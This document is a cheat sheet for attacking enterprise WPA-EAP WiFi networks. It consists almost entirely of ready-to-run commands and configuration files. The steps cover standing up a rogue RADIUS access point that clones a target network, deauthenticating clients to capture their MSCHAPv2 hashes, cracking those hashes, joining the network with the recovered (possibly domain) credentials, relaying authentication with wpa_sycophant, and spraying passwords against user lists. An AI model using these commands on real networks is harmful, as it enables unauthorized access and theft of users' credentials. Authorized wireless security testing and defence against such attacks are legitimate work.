# Enterprise WiFi

## Tools

- eaphammer: https://github.com/s0lst1c3/eaphammer

- asleap: https://github.com/joswr1ght/asleap

- wpa_sycophant: https://github.com/sensepost/wpa_sycophant

- air-hammer: https://github.com/Wh1t3Rh1n0/air-hammer/ 

## Monitor mode setup

```
sudo iw dev
```
```
sudo airmon-ng check kill
```
```
sudo airmon-ng start wlan0
```

## Capture credentials with a rogue RADIUS server

### 1) Deploy rogue RADIUS server

```
sudo eaphammer -i wlan1 --creds --essid TARGET_ESSID_TO_CLONE --channel TARGET_ESSID_CHANNEL_NUM --auth wpa-eap --negotiate balanced
```

### 2) Run a deauth attack to force a connection to our rogue RADIUS server


```
sudo airodump-ng --band a -c TARGET_ESSID_CHANNEL_NUM --essid TARGET_ESSID wlan0mon
```

```
sudo aireplay-ng -0 4 -a TARGET_BSSID -c TARGET_STATION wlan0mon
```

Then, after the deauth attack, the client tries to reauthenticate to our rogue server this time, eaphammer is capturing their PEAP-MSCHAPv2 challenge and converting the into NetNTLM Hashes in Hashcat and John the Ripper (JtR) formats.

### 3) Crack captured hash

Hashcat

```
echo 'HASHCAT_FORMAT_HASH' > mschap.hash
```
```
hashcat -m 5500 mschap.hash /home/user/wordlists/wifi-passwords.txt
```

Asleap

```
asleap -C CHALLENGE -R RESPONSE -W /home/user/wordlists/wifi-passwords.txt
```

### 4) Connect with recovered credentials

**PRO TIP: Recovered WiFi credentials can also be Domain credentials!**

Create a PEAP supplicant configuration (TARGET_SSID.conf)

```
network={
    ssid="TARGET_SSID"
    scan_ssid=1
    key_mgmt=WPA-EAP
    identity="DOMAIN\user"
    password="RECOVEREED_PASSWORD"
    eap=PEAP
    phase1="peapver=1"
    phase2="auth=MSCHAPV2"
}
```

Authenticate and obtain an address

```
sudo wpa_supplicant -Dnl80211 -i wlan1 -c TARGET_SSID.conf -B
```
```
sudo dhclient -v wlan1
```
## Relay Authentication

### 1) Create a relay.conf file

```
interface=wlan2
ssid=Branch-Tablets
channel=44
hw_mode=a
wpa=2
wpa_key_mgmt=WPA-EAP
ieee8021x=1
enable_sycophant=1
sycophant_dir=/tmp/
eap_server=1
eap_user_file=/tmp/relay/eap_user
ca_cert=/tmp/relay/ca.pem
server_cert=/tmp/relay/server.pem
private_key=/tmp/relay/server.key
```

### 2) Prepare the rogue's certificate and user file

Certificate

```
sudo mkdir -p /tmp/relay && cd /tmp/relay
```
```
sudo openssl req -x509 -newkey rsa:2048 -nodes -keyout ca.key -out ca.pem -days 365 -subj "/CN=Rogue CA"
```
```
sudo openssl req -newkey rsa:2048 -nodes -keyout server.key -out server.csr -subj "/CN=radius.rogue"
```
```
sudo openssl x509 -req -in server.csr -CA ca.pem -CAkey ca.key -CAcreateserial -out server.pem -days 365
```

User file

```
printf '*\tPEAP,TTLS,TLS,MD5,GTC\n"t"\tTTLS-MSCHAPV2,MSCHAPV2,MD5,GTC,TTLS-PAP,TTLS-CHAP,TTLS-MSCHAP\t"pass"\t[2]\n' | sudo tee /tmp/relay/eap_user > /dev/null
```

### 3) Start rogue access point

Free the radio first (optional if not used)

```
sudo pkill -f 'wpa_supplicant.*wlan1'
```
Then,

```
sudo hostapd /tmp/relay.conf
```
Modify the wpa_sycophant configuration file as follows:

| Field              | Shipped Value             | Required Value                                                                                                      |
|--------------------|---------------------------|----------------------------------------------------------------------------------------------------------------------|
| `ssid`             | `"TestingEAP"`            | The genuine network to authenticate to; in this example, `Branch-Office`.                                           |
| `bssid_blacklist`  | `00:14:22:01:23:45`      | The BSSID of the operator’s rogue access point, displayed by `hostapd-mana` at startup. This prevents the relay supplicant from associating with the rogue AP instead of the legitimate network. |

```
sudo cp /tools/wpa_sycophant/wpa_sychophant.conf /tmp/relay_sycophant.conf
```
```
sudo chown user:user /tmp/relay_sycophant.conf
```
```
sudo bash -c 'cd /tools/wpa_sycophant && ./wpa_sycophant.sh -c /tmp/relay_sycophant.conf -i wlan1'
```

### 4) Replay a Tablet onto Branch-Office

Run a deauth attack aimed at the tablet and spoofed from that access point

```
sudo aireplay-ng -0 4 -a TARGET_BSSID -c TARGET_STATION wlan0mon
```

### 5) Read the relayed response from your 2 terminals on hostapd and wpa_sycophant

## Credential Spraying

Eaphammer

```
sudo eaphammer --eap-spray -I wlan1 --user-list users.txt --password 'password123' -e SSID -c TARGET_ESSID_CHANNEL_NUM
```

Air-hammer (Preferred)

```
sudo python3 air-hammer.py -i wlan1 -e SSID -P 'password123' -u users.txt
```
